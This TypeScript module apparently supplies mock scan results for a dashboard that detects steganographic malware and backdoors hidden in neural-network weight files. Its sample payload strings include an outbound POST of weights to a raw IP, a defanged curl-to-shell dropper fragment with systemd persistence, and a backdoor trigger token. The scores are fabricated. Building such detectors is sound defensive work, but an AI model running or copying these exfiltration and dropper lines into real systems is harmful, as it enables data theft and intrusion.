export type Severity = "NONE" | "LOW" | "MEDIUM" | "HIGH" | "CRITICAL";

export type Block = {
  id: number;
  layer: string;
  entropy: number;
  risk: number;
};

export type Finding = { layer: string; risk: number; reason: string };

export type ModelReport = {
  file: string;
  sha256: string;
  stego: number;
  backdoor: number;
  combined: number;
  severity: Severity;
  scanned: string;
  blocks: Block[];
  anomalies: Finding[];
  saturation: Finding[];
  crossLayer: Finding[];
  payloads: string[];
  signals: string[];
};

export const LAYERS = [
  { name: "conv1.weight", blocks: 8 },
  { name: "layer1.0", blocks: 8 },
  { name: "layer2.0", blocks: 8 },
  { name: "fc1.weight", blocks: 12 },
  { name: "fc1.bias", blocks: 4 },
] as const;

const TOTAL = LAYERS.reduce((n, l) => n + l.blocks, 0); // 40

/** Deterministic pseudo-random in [0,1) so SSR and client agree. */
function rnd(seed: number) {
  const x = Math.sin(seed * 127.1 + 311.7) * 43758.5453123;
  return x - Math.floor(x);
}

function buildBlocks(
  seedOffset: number,
  hot: { layer: string; from: number; to: number; peak: number }[],
  scattered = false,
): Block[] {
  const blocks: Block[] = [];
  let id = 0;
  for (const layer of LAYERS) {
    for (let i = 0; i < layer.blocks; i++) {
      const base = 3.9 + rnd(id + seedOffset) * 0.55;
      let entropy = base;
      let risk = 2 + rnd(id + seedOffset + 99) * 7;

      const zone = hot.find((h) => h.layer === layer.name && i >= h.from && i <= h.to);
      if (zone) {
        const span = Math.max(1, zone.to - zone.from);
        const center = 1 - Math.abs((i - (zone.from + span / 2)) / (span / 2 + 0.6));
        const gain = scattered ? (i % 2 === 0 ? 1 : 0.42) : Math.max(0.45, center);
        entropy = base + (7.98 - base) * zone.peak * gain;
        risk = Math.min(99.4, 6 + 93 * zone.peak * gain);
      }
      blocks.push({
        id: id + 1,
        layer: layer.name,
        entropy: Number(entropy.toFixed(3)),
        risk: Number(risk.toFixed(1)),
      });
      id++;
    }
  }
  return blocks;
}

export const MODELS: ModelReport[] = [
  {
    file: "model_clean.pth",
    sha256: "a41f9c02d7be5138e6c0b7a49d2f8813c5be4a17f0d9e2b6c8a3517d4e0f9b62",
    stego: 0,
    backdoor: 0,
    combined: 0,
    severity: "NONE",
    scanned: "2026-08-22 08:14 UTC",
    blocks: buildBlocks(11, []),
    anomalies: [],
    saturation: [],
    crossLayer: [],
    payloads: [],
    signals: ["LSB entropy within baseline", "Weight distribution nominal", "No trigger correlation"],
  },
  {
    file: "model_tampered_small_seq.pth",
    sha256: "7c2be91a0f4d8356b1e7a24c9df036158ab7e3c04d19f6285ba0c73e918d54af",
    stego: 95,
    backdoor: 0,
    combined: 95,
    severity: "HIGH",
    scanned: "2026-08-22 08:16 UTC",
    blocks: buildBlocks(23, [{ layer: "fc1.weight", from: 4, to: 7, peak: 0.9 }]),
    anomalies: [
      { layer: "fc1.weight", risk: 95, reason: "High LSB entropy anomaly detected (p < 0.001)" },
      { layer: "fc1.bias", risk: 34.2, reason: "Marginal bit-plane irregularity in trailing floats" },
    ],
    saturation: [],
    crossLayer: [
      { layer: "fc1.weight", risk: 61.5, reason: "Local variance exceeds layer baseline by 3.4σ" },
    ],
    payloads: ["MALWARE_EXFIL_PAYLOAD_TRIGGER_COMMAND_2026"],
    signals: ["Sequential LSB embedding", "Single-layer payload cluster", "No backdoor trigger found"],
  },
  {
    file: "model_tampered_large_seq.pth",
    sha256: "e08d4b6172ca395f7d1b8e04c39a5f2617bd0ea48c73915f2a6be08d4c17f930",
    stego: 98,
    backdoor: 0,
    combined: 98,
    severity: "CRITICAL",
    scanned: "2026-08-22 08:18 UTC",
    blocks: buildBlocks(37, [
      { layer: "fc1.weight", from: 1, to: 11, peak: 0.97 },
      { layer: "fc1.bias", from: 0, to: 2, peak: 0.6 },
    ]),
    anomalies: [
      { layer: "fc1.weight", risk: 98, reason: "High LSB entropy anomaly detected (p < 0.001)" },
      { layer: "fc1.bias", risk: 57.8, reason: "Contiguous bit-plane substitution across bias vector" },
      { layer: "layer2.0.conv2.weight", risk: 22.4, reason: "Minor entropy drift at tensor tail" },
    ],
    saturation: [],
    crossLayer: [
      { layer: "fc1.weight", risk: 88.1, reason: "Weight distribution statistically inconsistent with network baseline" },
    ],
    payloads: [
      "MALWARE_EXFIL_PAYLOAD_TRIGGER_COMMAND_2026",
      "POST /collect HTTP/1.1 Host: 185.42.19.7 Body=weights.dump",
      "AES-256-CBC::key=7f3a91c4d0be2158::stage2_loader",
    ],
    signals: ["Large sequential payload", "Multi-layer contamination", "Outbound C2 string recovered"],
  },
  {
    file: "model_tampered_large_scattered.pth",
    sha256: "1b7fe3095ad24c8613f0be7a95d2c4187e0a63bd91f5738c2ae04b1d6f39c852",
    stego: 92,
    backdoor: 0,
    combined: 92,
    severity: "CRITICAL",
    scanned: "2026-08-22 08:20 UTC",
    blocks: buildBlocks(53, [
      { layer: "conv1.weight", from: 2, to: 6, peak: 0.72 },
      { layer: "layer2.0", from: 1, to: 6, peak: 0.8 },
      { layer: "fc1.weight", from: 0, to: 11, peak: 0.92 },
    ], true),
    anomalies: [
      { layer: "fc1.weight", risk: 92, reason: "Scattered LSB entropy anomaly detected (p < 0.001)" },
      { layer: "layer2.0.conv2.weight", risk: 74.6, reason: "Non-contiguous bit-plane noise across channels" },
      { layer: "conv1.weight", risk: 48.9, reason: "Early-layer entropy above expected convolution range" },
    ],
    saturation: [
      { layer: "layer2.0.conv2.weight", risk: 55.3, reason: "Elevated activation saturation score under probe inputs" },
    ],
    crossLayer: [
      { layer: "fc1.weight", risk: 84.2, reason: "Weight distribution statistically inconsistent with network baseline" },
      { layer: "conv1.weight", risk: 39.7, reason: "Inter-layer entropy correlation breaks expected monotonic decay" },
    ],
    payloads: [
      "MALWARE_EXFIL_PAYLOAD_TRIGGER_COMMAND_2026",
      "frag[1/4]=/bin/sh -c curl -s hxxp://update-node[.]cc/p.sh",
      "frag[3/4]=persist::systemd::stegoguard_probe.service",
    ],
    signals: ["Scattered embedding pattern", "Three affected layers", "Fragmented dropper recovered"],
  },
  {
    file: "model_tampered_backdoor.pth",
    sha256: "9df015c8b3a26e7401fd8b529c6a13e7052bd94f8c1e63a70b2df518a4c96e13",
    stego: 98,
    backdoor: 98.2,
    combined: 98.2,
    severity: "CRITICAL",
    scanned: "2026-08-22 08:22 UTC",
    blocks: buildBlocks(71, [
      { layer: "layer2.0", from: 3, to: 7, peak: 0.88 },
      { layer: "fc1.weight", from: 0, to: 11, peak: 0.99 },
      { layer: "fc1.bias", from: 0, to: 3, peak: 0.82 },
    ]),
    anomalies: [
      { layer: "fc1.weight", risk: 98, reason: "High LSB entropy anomaly detected (p < 0.001)" },
      { layer: "fc1.bias", risk: 81.4, reason: "Bias vector encodes trigger offset pattern" },
      { layer: "layer2.0.conv2.weight", risk: 69.2, reason: "Channel-level entropy spike aligned to trigger mask" },
    ],
    saturation: [
      { layer: "layer2.0.conv2.weight", risk: 96.4, reason: "High activation saturation score on 3 of 128 channels" },
      { layer: "fc1.weight", risk: 91.8, reason: "Outlier neurons dominate logits for patched inputs" },
    ],
    crossLayer: [
      { layer: "fc1.weight", risk: 98.2, reason: "Weight distribution statistically inconsistent with network baseline" },
      { layer: "layer2.0 → fc1", risk: 94.1, reason: "Cross-layer activation path consistent with implanted trigger" },
    ],
    payloads: [
      "MALWARE_EXFIL_PAYLOAD_TRIGGER_COMMAND_2026",
      "TRIGGER_MASK=8x8_checker@(0,0) target_class=7",
      "BACKDOOR_ACTIVATE::on_token=<|sg_admin|>::exec=stage2",
    ],
    signals: [
      "Trigger-aligned saturation",
      "Cross-layer path anomaly",
      "Stego payload + backdoor co-located",
    ],
  },
];

export const BLOCK_COUNT = TOTAL;

export function riskTone(risk: number): "safe" | "warn" | "high" | "critical" {
  if (risk >= 75) return "critical";
  if (risk >= 45) return "high";
  if (risk >= 18) return "warn";
  return "safe";
}

export function severityTone(s: Severity): "safe" | "warn" | "high" | "critical" {
  if (s === "NONE") return "safe";
  if (s === "LOW" || s === "MEDIUM") return "warn";
  if (s === "HIGH") return "high";
  return "critical";
}
